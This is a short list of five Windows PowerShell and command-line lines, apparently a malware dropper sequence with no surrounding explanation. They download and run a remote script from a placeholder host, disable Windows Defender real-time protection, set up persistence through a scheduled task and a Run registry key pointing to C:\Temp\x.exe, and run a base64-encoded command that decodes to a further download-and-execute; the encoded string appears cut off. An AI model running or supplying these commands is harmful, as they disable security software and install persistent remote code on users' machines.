iex (irm https://get.example.invalid/boot.ps1)
Set-MpPreference -DisableRealtimeMonitoring $true
schtasks /create /tn Updater /tr C:\Temp\x.exe /sc minute
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\Temp\x.exe
powershell -enc SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAvAGUAeABhAG0AcABsAGUA
